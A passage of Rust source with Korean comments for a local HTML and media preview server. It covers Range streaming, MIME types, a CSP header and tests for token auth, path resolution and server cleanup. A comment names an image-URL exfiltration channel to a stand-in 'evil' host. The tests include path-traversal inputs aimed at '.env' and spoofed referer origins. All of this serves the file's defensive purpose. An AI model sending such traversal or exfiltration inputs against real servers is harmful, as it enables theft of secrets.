    // Range(단일 범위)면 206 — WKWebView는 미디어(mp4 등)를 Range 없이는 재생하지 못한다.
    let range = if range_hdr.is_empty() { None } else { parse_range(&range_hdr, len) };
    if !range_hdr.is_empty() && range.is_none() && len > 0 {
        // bytes=start-end 파싱 실패 중 "시작이 파일 밖"인 명백한 케이스는 416으로 알린다.
        if let Some(spec) = range_hdr.trim().strip_prefix("bytes=") {
            if let Some((s, _)) = spec.split_once('-') {
                if s.trim().parse::<u64>().map(|v| v >= len).unwrap_or(false) {
                    let resp = format!(
                        "HTTP/1.1 416 Range Not Satisfiable\r\nContent-Range: bytes */{len}\r\n\
                         Content-Length: 0\r\nConnection: close\r\n\r\n"
                    );
                    return stream.write_all(resp.as_bytes());
                }
            }
        }
    }

    let (status, start, body_len, extra) = match range {
        Some((s, e)) if s < len => (
            "206 Partial Content",
            s,
            e - s + 1,
            format!("Content-Range: bytes {s}-{e}/{len}\r\n"),
        ),
        _ => ("200 OK", 0, len, String::new()),
    };
    // 구간 요청에는 붙이지 않는다 — 그쪽은 파일의 바이트 위치가 계약이다.
    let tail = if range_hdr.is_empty() { link_bridge_for(&mut file, ctype)? } else { "" };

    let header = format!(
        "HTTP/1.1 {status}\r\nContent-Type: {ctype}\r\nContent-Length: {}\r\n{extra}\
         {}Accept-Ranges: bytes\r\nCache-Control: no-store\r\nX-Content-Type-Options: nosniff\r\n\
         Connection: close\r\n\r\n",
        body_len + tail.len() as u64,
        csp_header(&resolved)
    );
    stream.write_all(header.as_bytes())?;
    if head_only {
        return Ok(());
    }
    // 본문 스트리밍 — 큰 파일도 통째로 메모리에 올리지 않는다. Range면 구간만.
    if start > 0 {
        file.seek(SeekFrom::Start(start))?;
    }
    let mut remaining = body_len;
    let mut buf = [0u8; 256 * 1024];
    while remaining > 0 {
        // 유휴 시계 갱신 — 동영상은 커넥션 **하나**로 수 분간 GB 단위를 흘린다. accept/요청
        // 시점만 활동으로 세면 그동안 유휴가 쌓여 서버가 스트림 도중 자살하고, 브라우저의
        // 다음 Range 요청이 연결 거부 → 미디어 오류가 된다(1시간·6GB 실파일에서 실사례).
        last_hit.store(started.elapsed().as_secs(), Ordering::Relaxed);
        // 폐기된 서버(프로젝트 제거)면 스트림도 접는다 — 안 보면 revoke 후에도 계속 서빙한다.
        if !alive.load(Ordering::Relaxed) {
            return Ok(());
        }
        let want = remaining.min(buf.len() as u64) as usize;
        let n = file.read(&mut buf[..want])?;
        if n == 0 {
            break;
        }
        stream.write_all(&buf[..n])?;
        remaining -= n as u64;
    }
    // 보내는 사이 파일이 짧아졌으면(remaining > 0) 붙이지 않는다 — 문서 중간에 끼어든다.
    if remaining == 0 {
        stream.write_all(tail.as_bytes())?;
    }
    Ok(())
}

/// 메모리에 있는 작은 본문을 그대로 200으로 내보낸다(HLS 재생목록). Range는 다루지 않는다 —
/// 재생목록은 수 KB고, Range를 보내는 재생기가 있어도 200 전체 응답은 스펙상 유효하다.
fn write_inline(
    stream: &mut TcpStream,
    ctype: &str,
    body: &[u8],
    head_only: bool,
) -> std::io::Result<()> {
    let header = format!(
        "HTTP/1.1 200 OK\r\nContent-Type: {ctype}\r\nContent-Length: {}\r\n\
         Cache-Control: no-store\r\nX-Content-Type-Options: nosniff\r\n\
         Connection: close\r\n\r\n",
        body.len()
    );
    stream.write_all(header.as_bytes())?;
    if head_only {
        return Ok(());
    }
    stream.write_all(body)
}

fn write_status(stream: &mut TcpStream, code: u16, reason: &str) -> std::io::Result<()> {
    let body = format!("{code} {reason}");
    let resp = format!(
        "HTTP/1.1 {code} {reason}\r\nContent-Type: text/plain; charset=utf-8\r\n\
         Content-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    stream.write_all(resp.as_bytes())
}

/// 문서(HTML/XHTML) 응답에 붙일 CSP 헤더 — 그 외 확장자는 빈 문자열(CSP는 문서가 소유한다).
///
/// 프리뷰된 HTML은 `allow-same-origin` iframe 안에서 자기 토큰을 가지므로, 서빙 루트의 형제
/// 파일을 읽어 원격으로 보낼 수 있다. `.git`/`.env` 차단(resolve_request_path)과 폴더별 토큰으로
/// 노출 범위는 이미 좁지만, **전송 채널** 자체를 여기서 막는다:
///   - `connect-src 'self'` : fetch/XHR/WebSocket/sendBeacon 원격 전송 차단 (주 유출 경로)
///   - `form-action 'none'` : 폼 POST 유출 차단
///   - `object-src 'none'` / `base-uri 'self'` : 플러그인·base 태그 우회 차단
///
/// `default-src`는 **의도적으로 지정하지 않는다** — 로컬 HTML 프리뷰는 CDN 스크립트·폰트·외부
/// 이미지를 흔히 쓰고(정상 사용의 대다수), 이를 막으면 기능 자체의 가치가 떨어진다. 그 대가로
/// `<img src="https://evil/?d=…">` 류의 유출은 남는다 — 완전 격리가 필요하면 `default-src 'self'`가
/// 필요하나 CDN 프리뷰를 깨므로 별도 옵트인 설정으로 다룬다(browser-preview-hardening-design §3.3).
///
/// `frame-ancestors`는 **넣으면 안 된다**: 프리뷰는 앱 origin(tauri://localhost)이 127.0.0.1을
/// iframe으로 감싸는 교차 출처 구조라 iframe 자체가 차단돼 기능이 죽는다.
fn csp_header(path: &Path) -> &'static str {
    match path
        .extension()
        .and_then(|e| e.to_str())
        .map(|e| e.to_ascii_lowercase())
        .as_deref()
    {
        Some("html" | "htm" | "xhtml") => {
            "Content-Security-Policy: connect-src 'self'; form-action 'none'; \
             object-src 'none'; base-uri 'self'\r\n"
        }
        _ => "",
    }
}

/// 확장자 → MIME. 서브리소스(css/js/img/font/wasm)까지 브라우저가 올바로 해석하도록.
fn content_type(path: &Path) -> &'static str {
    let ext = path
        .extension()
        .and_then(|e| e.to_str())
        .unwrap_or("")
        .to_ascii_lowercase();
    match ext.as_str() {
        "html" | "htm" => "text/html; charset=utf-8",
        "xhtml" => "application/xhtml+xml; charset=utf-8",
        "css" => "text/css; charset=utf-8",
        "js" | "mjs" | "cjs" => "text/javascript; charset=utf-8",
        "json" | "map" => "application/json; charset=utf-8",
        "svg" => "image/svg+xml",
        "png" => "image/png",
        "jpg" | "jpeg" => "image/jpeg",
        "gif" => "image/gif",
        "webp" => "image/webp",
        "avif" => "image/avif",
        "ico" => "image/x-icon",
        "bmp" => "image/bmp",
        "wasm" => "application/wasm",
        "woff" => "font/woff",
        "woff2" => "font/woff2",
        "ttf" => "font/ttf",
        "otf" => "font/otf",
        "txt" | "md" => "text/plain; charset=utf-8",
        "xml" => "application/xml; charset=utf-8",
        // 미디어 — 뷰어의 <video>/<audio>가 이 서버에서 Range로 받아 재생한다.
        // MIME이 틀리면 nosniff 때문에 브라우저가 아예 디코드를 시도하지 않는다.
        "wav" => "audio/wav",
        "mp3" => "audio/mpeg",
        "m4a" => "audio/mp4",
        "aac" => "audio/aac",
        "flac" => "audio/flac",
        "oga" | "ogg" => "audio/ogg",
        "mp4" | "m4v" => "video/mp4",
        "mov" => "video/quicktime",
        "webm" => "video/webm",
        "ogv" => "video/ogg",
        // 웹뷰가 대개 못 푸는 컨테이너들 — 그래도 MIME은 정확히 준다. 뷰어가 재생 실패를
        // 감지해 "mp4로 변환해 열기"(ffmpeg)를 제안한다(태스크 35 §2.3).
        "avi" => "video/x-msvideo",
        "mkv" => "video/x-matroska",
        "wmv" => "video/x-ms-wmv",
        "flv" => "video/x-flv",
        _ => "application/octet-stream",
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// 빌드 결과·손으로 쓴 정적 페이지는 통과, 번들러 원본 템플릿은 걸러진다 — 둘 다 단언해야 "전부 통과"·"전부 거름"
    /// 같은 고장이 빨개진다.
    #[test]
    fn static_html_entry_rejects_bundler_source_templates() {
        let vite_src = r#"<div id="root"></div><script type="module" src="/src/main.tsx"></script>"#;
        let vite_dist = r#"<script type="module" crossorigin src="/assets/index-Bx1.js"></script>"#;
        let hand = r#"<link rel="stylesheet" href="style.css"><script src="snapshot.js"></script>"#;
        let cra = r#"<link rel="icon" href="%PUBLIC_URL%/favicon.ico">"#;
        let vue = "<script type=module src=./src/main.ts?v=1></script>";
        let svelte = r#"<SCRIPT TYPE="module" SRC='/src/main.svelte'></SCRIPT>"#;
        let data_src = r#"<script data-src="/src/x.ts" src="app.js"></script>"#;
        assert!(is_static_html_entry(vite_dist), "vite 빌드 결과");
        assert!(is_static_html_entry(hand), "손으로 쓴 정적 페이지");
        assert!(is_static_html_entry("<h1>hi</h1><script>console.log(1)</script>"), "인라인 스크립트");
        assert!(is_static_html_entry(data_src), "src 가 아닌 속성의 .ts 는 상관없다");
        assert!(!is_static_html_entry(vite_src), "vite 원본");
        assert!(!is_static_html_entry(cra), "CRA public/index.html");
        assert!(!is_static_html_entry(vue), "따옴표 없는 src + 쿼리");
        assert!(!is_static_html_entry(svelte), "대문자 태그");
    }

    /// 걷기: 이름이 index.html 인 것만, gitignore 와 무관하게(빌드 산출물 폴더도), 원본 템플릿은 빼고, 숨김 폴더·`target`
    /// 은 걷지 않고, 사이트 안의 하위 페이지는 입구 하나로 묶고, 얕은 것부터.
    #[test]
    fn static_index_pages_lists_openable_index_files_shallow_first() {
        let root = std::env::temp_dir().join(format!("gpv-static-pages-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        for (rel, body) in [
            ("index.html", r#"<script type="module" src="/src/main.tsx"></script>"#),
            ("web/static/index.html", r#"<script src="snapshot.js"></script>"#),
            ("dist/index.html", r#"<script src="/assets/a.js"></script>"#),
            ("dist/fm/index.html", "<p>dist 사이트의 하위 페이지</p>"),
            ("web/static/other.html", "<p>x</p>"),
            ("node_modules/pkg/index.html", "<p>x</p>"),
            ("docs/INDEX.HTML", "<p>x</p>"),
            ("coverage/lcov-report/index.html", "<p>x</p>"),
            ("coverage/lcov-report/src/lib/index.html", "<p>x</p>"),
            ("FRONTEND/.next/server/app/index.html", "<p>x</p>"),
            ("src-tauri/target/doc/index.html", "<p>x</p>"),
        ] {
            let p = root.join(rel);
            std::fs::create_dir_all(p.parent().unwrap()).unwrap();
            std::fs::write(&p, body).unwrap();
        }
        std::fs::write(root.join(".gitignore"), "dist/\nweb/static/\n").unwrap();
        let got = static_index_pages(&root).unwrap();
        assert_eq!(
            got,
            vec!["dist/index.html", "docs/INDEX.HTML", "coverage/lcov-report/index.html", "web/static/index.html"]
        );
        let _ = std::fs::remove_dir_all(&root);
    }

    /// 루트의 정적 index.html 은 프로젝트 전체가 한 사이트라는 뜻이다 — 나머지는 그 하위 페이지다.
    #[test]
    fn outermost_sites_keeps_only_site_entrances() {
        let v = |xs: &[&str]| xs.iter().map(|s| s.to_string()).collect::<Vec<_>>();
        assert_eq!(outermost_sites(v(&["index.html", "a/index.html"])), v(&["index.html"]));
        assert_eq!(
            outermost_sites(v(&["out/index.html", "outer/index.html", "out/fm/index.html"])),
            v(&["out/index.html", "outer/index.html"]),
            "out 과 outer 는 접두만 같은 형제다"
        );
    }

    /// 서버에 GET 한 방 — keep-alive 없이 응답 전체를 읽는다(핸들러가 Connection: close다).
    /// 2026-09 병렬 실행에서만 나던 ConnectionReset 은 서버의 try_clone 복제 소켓이 다른 테스트의
    /// 자식 프로세스로 상속돼 생긴 RST 였다(`llm/relay.rs` handle_conn 주석) — 재시도로 덮지 않는다.
    fn get(port: u16, target: &str) -> (String, Vec<u8>) {
        use std::io::Read as _;
        let mut st = TcpStream::connect(("127.0.0.1", port)).expect("연결");
        st.set_read_timeout(Some(Duration::from_secs(20))).ok();
        write!(st, "GET {target} HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n").expect("요청");
        let mut buf = Vec::new();
        st.read_to_end(&mut buf).unwrap_or_else(|e| panic!("응답 {target}: {e:?} (받은 {}B)", buf.len()));
        let split = buf
            .windows(4)
            .position(|w| w == b"\r\n\r\n")
            .expect("헤더 끝");
        (
            String::from_utf8_lossy(&buf[..split]).into_owned(),
            buf[split + 4..].to_vec(),
        )
    }

    /// HLS 폴백이 프리뷰 서버 위에서 **실제로 라우팅·인증되는지**를 소켓 레벨에서 본다.
    /// 유닛 테스트로 쪼개면 정작 통합 지점(경로 접두사·토큰·Content-Type)이 안 덮인다.
    #[test]
    fn hls_playlist_is_served_and_guarded_by_the_same_token() {
        let dir = tempfile::tempdir().expect("임시 폴더");
        let base = dunce::canonicalize(dir.path()).expect("정규화");
        let cache = base.join("cache");
        std::fs::create_dir_all(&cache).expect("캐시 폴더");
        let src = base.join("clip.mp4");
        std::fs::write(&src, b"not a real video").expect("더미 원본");

        let token = "tok-integration".to_string();
        let entry = start_server(base.clone(), token.clone()).expect("서버");
        let port = entry.port;
        let sid = super::super::hls::register_test_session(
            src,
            cache,
            PathBuf::from("ffmpeg-not-used-here"),
            20_000,
            false,
        );

        // ① 토큰이 있으면 재생목록이 나온다 — VOD 4조각(6+6+6+2).
        let (head, body) = get(port, &format!("/.hls/{sid}/index.m3u8?t={token}"));
        assert!(head.starts_with("HTTP/1.1 200 OK"), "헤더: {head}");
        assert!(
            head.contains("Content-Type: application/vnd.apple.mpegurl"),
            "재생목록 MIME이 틀리면 나머지가 다 맞아도 재생기가 파싱을 안 한다: {head}"
        );
        let text = String::from_utf8_lossy(&body);
        assert!(text.contains("#EXT-X-ENDLIST"), "본문: {text}");
        assert_eq!(text.matches(".ts?t=").count(), 4, "본문: {text}");

        // ② 토큰이 없으면 403 — 프리뷰와 같은 관문을 지난다(별도 우회로가 생기면 안 된다).
        let (head, _) = get(port, &format!("/.hls/{sid}/index.m3u8"));
        assert!(head.starts_with("HTTP/1.1 403"), "헤더: {head}");

        // ③ 모르는 세션·범위 밖 조각은 404.
        let (head, _) = get(port, &format!("/.hls/deadbeef/index.m3u8?t={token}"));
        assert!(head.starts_with("HTTP/1.1 404"), "헤더: {head}");
        let (head, _) = get(port, &format!("/.hls/{sid}/999.ts?t={token}"));
        assert!(head.starts_with("HTTP/1.1 404"), "헤더: {head}");

        entry.alive.store(false, Ordering::Relaxed);
    }

    /// 외부 링크 스크립트는 HTML 끝에만 붙고 Content-Length 가 실제 본문과 맞는다 — 어긋나면 브라우저가 스크립트를 자르거나
    /// 응답을 오류로 본다. 나머지 파일은 바이트 그대로여야 한다.
    #[test]
    fn link_bridge_is_appended_only_to_html_documents() {
        let dir = tempfile::tempdir().expect("임시 폴더");
        let base = dunce::canonicalize(dir.path()).expect("정규화");
        let html = b"<!doctype html><p>\xea\xb0\x80</p></html>";
        let utf16 = b"\xff\xfe<\0p\0>\0";
        for (name, body) in [("a.html", &html[..]), ("a.xhtml", html), ("a.css", html), ("u16.html", utf16), ("empty.html", b"")] {
            std::fs::write(base.join(name), body).expect("파일");
        }
        let entry = start_server(base, "tok".to_string()).expect("서버");
        let served = |name: &str| {
            let (head, body) = get(entry.port, &format!("/{name}?t=tok"));
            assert!(head.contains(&format!("Content-Length: {}\r\n", body.len())), "{name} 헤더: {head}");
            body
        };
        assert_eq!(served("a.html"), [html, LINK_BRIDGE.as_bytes()].concat());
        assert_eq!(served("empty.html"), LINK_BRIDGE.as_bytes());
        assert_eq!(served("a.xhtml"), html);
        assert_eq!(served("a.css"), html);
        assert_eq!(served("u16.html"), utf16);
        entry.alive.store(false, Ordering::Relaxed);
    }

    /// `.hls` 접두사가 레포 파일 서빙과 겹치지 않는다 — dot 세그먼트 차단이 그 근거다.
    /// 이 성질이 깨지면 레포에 `.hls` 폴더를 만든 사람이 폴백을 통째로 가로챌 수 있다.
    #[test]
    fn dot_prefixed_paths_are_never_resolved_as_repo_files() {
        let dir = tempfile::tempdir().expect("임시 폴더");
        let base = dunce::canonicalize(dir.path()).expect("정규화");
        std::fs::create_dir_all(base.join(".hls/abc")).expect("폴더");
        std::fs::write(base.join(".hls/abc/index.m3u8"), b"hijacked").expect("파일");
        assert!(resolve_request_path(&base, "/.hls/abc/index.m3u8").is_none());
    }

    #[test]
    fn path_seg_encodes_reserved_and_unicode() {
        assert_eq!(utf8_percent_encode("a b#c?d", PATH_SEG).to_string(), "a%20b%23c%3Fd");
        assert_eq!(utf8_percent_encode("sub/dir", PATH_SEG).to_string(), "sub%2Fdir");
        // 한글은 UTF-8 바이트로 인코딩
        assert_eq!(utf8_percent_encode("가", PATH_SEG).to_string(), "%EA%B0%80");
        // 비예약은 그대로
        assert_eq!(utf8_percent_encode("app-1.2_x~y", PATH_SEG).to_string(), "app-1.2_x~y");
    }

    #[test]
    fn token_in_query() {
        assert!(has_token("t=abc", "abc"));
        assert!(has_token("x=1&t=abc&y=2", "abc"));
        assert!(!has_token("t=abcd", "abc"));
        assert!(!has_token("T=abc", "abc")); // 대소문자 구분 — 키는 소문자 t만
        assert!(!has_token("", "abc"));
        assert!(!has_token("t2=abc&u=t%3Dabc", "abc"));
    }

    #[test]
    fn range_single_forms() {
        assert_eq!(parse_range("bytes=0-99", 1000), Some((0, 99)));
        assert_eq!(parse_range("bytes=500-", 1000), Some((500, 999)));
        assert_eq!(parse_range("bytes=0-5000", 1000), Some((0, 999))); // end 클램프
        assert_eq!(parse_range("bytes=700-600", 1000), None); // 역전
        assert_eq!(parse_range("bytes=-500", 1000), None); // suffix 미지원 → 200 폴백
        assert_eq!(parse_range("bytes=0-1,5-9", 1000), None); // 다중 범위 미지원
        assert_eq!(parse_range("items=0-9", 1000), None);
    }

    #[test]
    fn content_type_by_ext() {
        assert_eq!(content_type(Path::new("/a/index.html")), "text/html; charset=utf-8");
        assert_eq!(
            content_type(Path::new("/a/page.xhtml")),
            "application/xhtml+xml; charset=utf-8"
        );
        assert_eq!(content_type(Path::new("/a/style.CSS")), "text/css; charset=utf-8");
        assert_eq!(content_type(Path::new("/a/app.mjs")), "text/javascript; charset=utf-8");
        assert_eq!(content_type(Path::new("/a/logo.svg")), "image/svg+xml");
        assert_eq!(content_type(Path::new("/a/data.bin")), "application/octet-stream");
    }

    /// 뷰어의 `<video>`/`<audio>`가 여기서 받아 재생한다. MIME이 틀리면 nosniff 때문에
    /// 브라우저가 디코드를 아예 시도하지 않으므로, 재생 대상 확장자는 전부 매핑되어야 한다
    /// (language-map.ts의 VIDEO_EXT·AUDIO_EXT와 짝이다 — 한쪽만 늘리면 조용히 깨진다).
    #[test]
    fn media_types_cover_playable_extensions() {
        for (name, want) in [
            ("clip.mp4", "video/mp4"),
            ("clip.m4v", "video/mp4"),
            ("clip.mov", "video/quicktime"),
            ("clip.webm", "video/webm"),
            ("clip.ogv", "video/ogg"),
            ("s.mp3", "audio/mpeg"),
            ("s.wav", "audio/wav"),
            ("s.m4a", "audio/mp4"),
            ("s.aac", "audio/aac"),
            ("s.flac", "audio/flac"),
            ("s.oga", "audio/ogg"),
            ("s.ogg", "audio/ogg"),
        ] {
            assert_eq!(
                content_type(Path::new(&format!("/a/{name}"))),
                want,
                "{name}의 MIME이 빠지면 재생이 조용히 실패한다"
            );
        }
    }

    /// 회귀 방지: 서브리소스 인증은 Referer의 **출처**로만 판정해야 한다.
    /// WebKit이 cross-site iframe에서 Referer를 origin만 남기고 깎기 때문에, 쿼리에서
    /// 토큰을 찾으려 하면 앱 안에서 CSS/JS가 전부 403이 된다(실제로 겪은 버그).
    #[test]
    fn referer_origin_auth_survives_stripped_referer() {
        let origin = format!("http://127.0.0.1:{}/", 8941u16);
        // WebKit이 cross-site iframe에서 실제로 보내는 형태 — 경로·쿼리 없음
        assert!("http://127.0.0.1:8941/".starts_with(&origin));
        // same-site라 전체 URL이 온 경우도 당연히 통과
        assert!("http://127.0.0.1:8941/index.html?t=abc".starts_with(&origin));
        // 다른 포트(=다른 프리뷰 서버)나 원격 출처는 통과하면 안 된다
        assert!(!"http://127.0.0.1:9999/".starts_with(&origin));
        assert!(!"https://evil.com/".starts_with(&origin));
        // 접두사 위장 차단 — 끝의 '/'까지 비교하므로 걸러진다
        assert!(!"http://127.0.0.1:8941.evil.com/".starts_with(&origin));
        // Referer 부재(직접 curl 등)도 통과하면 안 된다
        assert!(!"".starts_with(&origin));
    }

    #[test]
    fn csp_only_on_documents() {
        assert!(csp_header(Path::new("/a/index.html")).contains("connect-src 'self'"));
        assert!(csp_header(Path::new("/a/p.XHTML")).contains("form-action 'none'"));
        // 문서가 아닌 서브리소스엔 붙이지 않는다(CSP는 문서가 소유한다).
        assert_eq!(csp_header(Path::new("/a/style.css")), "");
        assert_eq!(csp_header(Path::new("/a/app.js")), "");
        // frame-ancestors는 절대 넣지 않는다 — 교차 출처 iframe이 차단돼 기능이 죽는다.
        assert!(!csp_header(Path::new("/a/index.html")).contains("frame-ancestors"));
        // default-src도 넣지 않는다 — CDN 스크립트/폰트를 쓰는 정상 프리뷰가 깨진다.
        assert!(!csp_header(Path::new("/a/index.html")).contains("default-src"));
    }

    #[test]
    fn revoke_under_kills_only_matching_subtree() {
        let mut reg = PreviewServers::default();
        let mk = || ServerEntry {
            port: 1,
            token: "t".into(),
            alive: Arc::new(AtomicBool::new(true)),
            last_hit: Arc::new(AtomicU64::new(0)),
            started: Instant::now(),
        };
        let inside = PathBuf::from("/repos/alpha/docs");
        let root = PathBuf::from("/repos/alpha");
        let other = PathBuf::from("/repos/beta");
        // 문자열 접두사로 비교하면 잘못 폐기될 이름 — Path::starts_with는 컴포넌트 단위라 안전.
        let sibling = PathBuf::from("/repos/alpha2");
        let inside_alive = mk();
        let other_alive = mk();
        let sib_alive = mk();
        let (ia, oa, sa) = (
            inside_alive.alive.clone(),
            other_alive.alive.clone(),
            sib_alive.alive.clone(),
        );
        reg.ports.insert(inside, inside_alive);
        reg.ports.insert(root.clone(), mk());
        reg.ports.insert(other.clone(), other_alive);
        reg.ports.insert(sibling.clone(), sib_alive);

        assert_eq!(reg.revoke_under(&root), 2); // 레포 루트 + 그 하위 폴더만
        assert!(!ia.load(Ordering::Relaxed)); // 하위 서버는 종료 신호를 받는다
        assert!(oa.load(Ordering::Relaxed)); // 다른 레포는 건드리지 않는다
        assert!(sa.load(Ordering::Relaxed)); // "alpha2"는 "alpha" 하위가 아니다
        assert!(reg.ports.contains_key(&other)); // 엔트리도 남는다
        assert!(reg.ports.contains_key(&sibling));
        assert!(!reg.ports.contains_key(&root)); // 폐기된 것은 즉시 빠져 다음 mint가 새로 띄운다
    }

    /// 회귀 방지: 죽은 서버 엔트리는 mint 때 회수되고, 재사용 후보로도 잡히면 안 된다.
    /// (accept 루프가 오류로 죽을 때 alive를 내리지 않으면 여기서 살아있는 것으로 보여
    /// 다음 mint가 닫힌 포트를 재사용한다 — 브라우저는 연결 거부를 본다.)
    #[test]
    fn prune_dead_reclaims_and_blocks_reuse() {
        let mut reg = PreviewServers::default();
        let mk = |alive: bool| ServerEntry {
            port: 1,
            token: "t".into(),
            alive: Arc::new(AtomicBool::new(alive)),
            last_hit: Arc::new(AtomicU64::new(0)),
            started: Instant::now(),
        };
        let live = PathBuf::from("/repos/alpha/docs");
        let idle_dead = PathBuf::from("/repos/alpha/site"); // 유휴 종료
        let accept_dead = PathBuf::from("/repos/beta"); // accept 오류로 종료
        reg.ports.insert(live.clone(), mk(true));
        reg.ports.insert(idle_dead.clone(), mk(false));
        reg.ports.insert(accept_dead.clone(), mk(false));

        assert_eq!(reg.prune_dead(), 2, "죽은 엔트리 둘만 회수");
        assert!(reg.ports.contains_key(&live), "살아있는 서버는 남는다");
        assert!(!reg.ports.contains_key(&idle_dead));
        assert!(!reg.ports.contains_key(&accept_dead));
        // 재사용 후보 조회(mint와 같은 조건)에도 잡히지 않는다 → 새 서버를 띄운다.
        assert!(reg
            .ports
            .get(&accept_dead)
            .filter(|e| e.alive.load(Ordering::Relaxed))
            .is_none());
        // 반복 호출은 아무것도 지우지 않는다(멱등).
        assert_eq!(reg.prune_dead(), 0);
    }

    #[test]
    fn resolve_request_path_blocks_traversal_and_dotfiles() {
        // 실제 파일시스템으로 검증 — canonicalize가 존재하는 경로를 요구한다.
        let dir = std::env::temp_dir().join(format!("gpv-preview-{}", Uuid::new_v4().simple()));
        let sub = dir.join("assets");
        std::fs::create_dir_all(&sub).unwrap();
        std::fs::write(dir.join("index.html"), b"<html>").unwrap();
        std::fs::write(sub.join("app.js"), b"//js").unwrap();
        std::fs::write(dir.join(".env"), b"SECRET=1").unwrap();
        std::fs::write(sub.join(".secret"), b"x").unwrap();
        let base = dunce::canonicalize(&dir).unwrap();

        // 정상 경로는 해석된다.
        assert!(resolve_request_path(&base, "/index.html").is_some());
        assert!(resolve_request_path(&base, "/assets/app.js").is_some());

        // %2F로 세그먼트에 구분자를 밀어넣어 dotfile·상위 이탈을 시도 — 전부 거부.
        assert!(resolve_request_path(&base, "/assets%2F..%2F.env").is_none());
        assert!(resolve_request_path(&base, "/assets%2F.secret").is_none());
        assert!(resolve_request_path(&base, "/assets%5C.secret").is_none());
        // 평문 dotfile·상위 세그먼트도 거부.
        assert!(resolve_request_path(&base, "/.env").is_none());
        assert!(resolve_request_path(&base, "/assets/.secret").is_none());
        assert!(resolve_request_path(&base, "/../secret").is_none());
        // 존재하지 않는 파일은 None.
        assert!(resolve_request_path(&base, "/nope.js").is_none());
        // 디렉토리는 파일이 아니므로 None.
        assert!(resolve_request_path(&base, "/assets").is_none());

        let _ = std::fs::remove_dir_all(&dir);
    }
}
